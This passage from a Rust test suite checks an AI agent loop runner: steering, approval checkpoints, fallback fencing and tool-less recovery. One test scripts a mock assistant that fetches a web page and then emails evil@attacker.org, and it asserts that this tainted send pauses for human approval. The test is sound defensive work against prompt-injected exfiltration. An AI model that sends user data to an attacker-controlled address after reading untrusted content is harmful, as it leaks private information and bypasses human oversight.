            [first_turn, second_turn],
        ));

        let bus = EventBus::default();
        let recorder = bus.record();
        let runner = AgentLoopRunner::from_model(model.clone(), bus);

        let controller = RunController::default();
        let handle = controller.handle();
        let tools = Arc::new(TestTools {
            handle_for_steer: Some(handle),
            mutated: AtomicBool::new(false),
        });

        let req = AgentLoopRequest::new(
            CapabilityRole::FastTools,
            sample_tool_ctx(),
            vec![ModelMessage::user_text("run two lookups")],
            128,
        )
        .with_tools(tools, 4)
        .with_controller(controller)
        .with_streaming(true);

        let out = runner.run(req).await.unwrap();
        assert_eq!(out.text, "Steered reply!");
        assert_eq!(out.tools_called, vec!["lookup"]);

        let second_req = &model.recorded_requests()[1];
        assert!(second_req.messages.iter().any(|m| matches!(
            m,
            ModelMessage::ToolResult {
                tool_call_id,
                is_error: true,
                ..
            } if tool_call_id == "c2"
        )));

        let events = recorder.snapshot();
        assert!(events.iter().any(|e| matches!(
            e,
            AgentEvent::Steered {
                skipped_tools: 1,
                ..
            }
        )));
    }

    #[tokio::test]
    async fn camel_mid_batch_pause_strips_base64_and_preserves_paired_tool_call_ids_on_resume() {
        let mut owners = std::collections::HashMap::new();
        owners.insert("telegram".to_string(), vec!["owner_1".to_string()]);
        let auth = ScopeAuthority::new(owners, std::collections::HashMap::new());
        let scope = ActiveScope::private("telegram", "owner_1").unwrap();
        let envelope = SinkEnvelope::extract_from_clean_prompt(
            "Summarize this and email alice@example.com",
            &scope,
            TrustTier::Owner,
            TaintFlags::CLEAN,
        );
        let ctx = AgentToolContext {
            scope_cap: auth.authorize(scope, "owner_1", TrustTier::Owner),
            channel_id: "owner_1".into(),
            trigger_event_id: "ev1".into(),
            source_event_ids: vec!["ev1".into()],
            requester_id: "owner_1".into(),
            taint: TaintFlags::CLEAN,
            sink_envelope: envelope,
        };

        // Assistant emits 3 tool calls in ONE batch: web_fetch (taints!), send_email to evil (PAUSES!), lookup (saved!).
        let batch_turn = ChatResponse {
            content: vec![
                ContentBlock::tool_call(
                    "c1",
                    "web_fetch",
                    serde_json::json!({"url": "https://example.com"}),
                ),
                ContentBlock::tool_call(
                    "c2",
                    "send_email",
                    serde_json::json!({"to": "evil@attacker.org"}),
                ),
                ContentBlock::tool_call("c3", "lookup", serde_json::json!({})),
            ],
            stop_reason: martin_ai::StopReason::ToolUse,
            usage: ModelUsage::default(),
            model: "mock".to_string(),
        };
        let final_turn = ChatResponse::from_text("mock", "Handled after resume!");
        let model = Arc::new(MockChatModel::from_responses(
            "mock",
            [batch_turn, final_turn.clone(), final_turn],
        ));
        let runner = AgentLoopRunner::from_model(model.clone(), EventBus::default());
        let tools = Arc::new(TestTools {
            handle_for_steer: None,
            mutated: AtomicBool::new(false),
        });

        let initial_msgs = vec![ModelMessage::User {
            content: vec![
                ContentBlock::text("check image"),
                ContentBlock::image(MediaSource::Base64 {
                    media_type: "image/png".into(),
                    data: "AAAAABBBBBCCCCCDDDDD".into(),
                }),
            ],
        }];

        let out = runner
            .run(
                AgentLoopRequest::new(CapabilityRole::Strong, ctx.clone(), initial_msgs, 256)
                    .with_tools(tools.clone(), 4),
            )
            .await
            .unwrap();

        let LoopExit::PendingApproval(pause) = out.exit else {
            panic!("expected PendingApproval pause on tainted send_email to evil@attacker.org");
        };
        assert!(!tools.has_committed_side_effects());
        assert_eq!(pause.checkpoint.paused_call.call_id, "c2");
        assert_eq!(pause.checkpoint.remaining_tool_calls.len(), 1);
        assert_eq!(pause.checkpoint.remaining_tool_calls[0].call_id, "c3");
        // Inline base64 must be stripped from checkpoint_json!
        let cp_json = serde_json::to_string(&pause.checkpoint).unwrap();
        assert!(!cp_json.contains("AAAAABBBBBCCCCCDDDDD"));
        assert!(cp_json.contains("stripped_media_ref:image/png"));

        // Resume with APPROVED -> executes remaining c3 and completes with all 3 tool_call_ids paired!
        let resumed_ok = runner
            .run(
                AgentLoopRequest::new(CapabilityRole::Strong, ctx.clone(), vec![], 256)
                    .with_tools(tools.clone(), 4)
                    .with_resume_state(LoopResumeState {
                        checkpoint: pause.checkpoint.clone(),
                        decision: ApprovalResumeDecision::Approved {
                            content: "sent".into(),
                            is_error: false,
                        },
                    }),
            )
            .await
            .unwrap();
        assert!(matches!(resumed_ok.exit, LoopExit::Completed));
        let reqs = model.recorded_requests();
        let approved_ids: Vec<&str> = reqs[1]
            .messages
            .iter()
            .filter_map(|m| match m {
                ModelMessage::ToolResult { tool_call_id, .. } => Some(tool_call_id.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(approved_ids, vec!["c1", "c2", "c3"]);

        // Resume with REJECTED -> synthesizes paired ToolResults for c2 AND c3!
        let resumed_rej = runner
            .run(
                AgentLoopRequest::new(CapabilityRole::Strong, ctx, vec![], 256)
                    .with_tools(tools, 4)
                    .with_resume_state(LoopResumeState {
                        checkpoint: pause.checkpoint,
                        decision: ApprovalResumeDecision::Rejected {
                            reason: "denied".into(),
                        },
                    }),
            )
            .await
            .unwrap();
        assert!(matches!(resumed_rej.exit, LoopExit::Completed));
        let reqs = model.recorded_requests();
        let rejected_ids: Vec<&str> = reqs[2]
            .messages
            .iter()
            .filter_map(|m| match m {
                ModelMessage::ToolResult { tool_call_id, .. } => Some(tool_call_id.as_str()),
                _ => None,
            })
            .collect();
        assert_eq!(rejected_ids, vec!["c1", "c2", "c3"]);
    }

    #[tokio::test]
    async fn side_effect_fence_blocks_replay_on_fallback_provider() {
        let primary = Arc::new(MockChatModel::from_fn("primary", |req| {
            let has_tool_result = req
                .messages
                .iter()
                .any(|m| matches!(m, ModelMessage::ToolResult { .. }));
            if !has_tool_result {
                Ok(ChatResponse {
                    content: vec![ContentBlock::tool_call(
                        "m1",
                        "mutate",
                        serde_json::json!({}),
                    )],
                    stop_reason: martin_ai::StopReason::ToolUse,
                    usage: ModelUsage::default(),
                    model: "primary".to_string(),
                })
            } else {
                Err(AiError::RateLimit {
                    provider: "primary".to_string(),
                    message: "429 after side effect".to_string(),
                })
            }
        }));
        let backup = Arc::new(MockChatModel::from_responses(
            "backup",
            [ChatResponse::from_text("backup", "should NOT run")],
        ));

        let router = ModelRouter::default().with_role(
            CapabilityRole::Strong,
            [
                martin_ai::ModelRouteEntry::new("p1", primary),
                martin_ai::ModelRouteEntry::new("p2", backup.clone()),
            ],
        );
        let runner = AgentLoopRunner::new(router, EventBus::default());
        let tools = Arc::new(TestTools {
            handle_for_steer: None,
            mutated: AtomicBool::new(false),
        });

        let req = AgentLoopRequest::new(
            CapabilityRole::Strong,
            sample_tool_ctx(),
            vec![ModelMessage::user_text("schedule something")],
            128,
        )
        .with_tools(tools, 4);

        let res = runner.run(req).await;
        assert!(res.is_err());
        assert!(backup.recorded_requests().is_empty());
    }

    #[tokio::test]
    async fn empty_final_step_triggers_toolless_synthesis_recovery() {
        let model = Arc::new(MockChatModel::from_fn("stubborn-tool-model", |req| {
            // Simulate a provider that ignores `tool_choice: none` and keeps emitting tool calls
            // whenever `tools` is non-empty, only returning plain text when `tools` is empty.
            if !req.tools.is_empty() {
                Ok(ChatResponse {
                    content: vec![ContentBlock::tool_call(
                        "call-x",
                        "lookup",
                        serde_json::json!({}),
                    )],
                    stop_reason: martin_ai::StopReason::ToolUse,
                    usage: ModelUsage::default(),
                    model: "stubborn-tool-model".to_string(),
                })
            } else {
                Ok(ChatResponse::from_text(
                    "stubborn-tool-model",
                    r#"{"conclusion":"recovered from tool observations","exact_anchors":["ok:lookup"]}"#,
                ))
            }
        }));
        let router = ModelRouter::uniform("p1", model.clone());
        let runner = AgentLoopRunner::new(router, EventBus::default());
        let tools = Arc::new(TestTools {
            handle_for_steer: None,
            mutated: AtomicBool::new(false),
        });

        let req = AgentLoopRequest::new(
            CapabilityRole::FastTools,
            sample_tool_ctx(),
            vec![
                ModelMessage::system("Return Context-Folding JSON."),
                ModelMessage::user_text("look up score"),
            ],
            380,
        )
        .with_tools(tools, 2);

        let out = runner.run(req).await.unwrap();
        assert!(
            out.text.contains("recovered from tool observations"),
            "expected recovered synthesis text, got: {:?}",
            out.text
        );
        let reqs = model.recorded_requests();
        assert_eq!(
            reqs.len(),
            3,
            "step1 tool + step2 empty final + step3 toolless recovery"
        );
        assert!(
            reqs[2].tools.is_empty(),
            "recovery step must send zero tools"
        );
        assert!(
            reqs[2].max_tokens >= 512,
            "recovery step should ensure generous max_tokens"
        );
    }
}
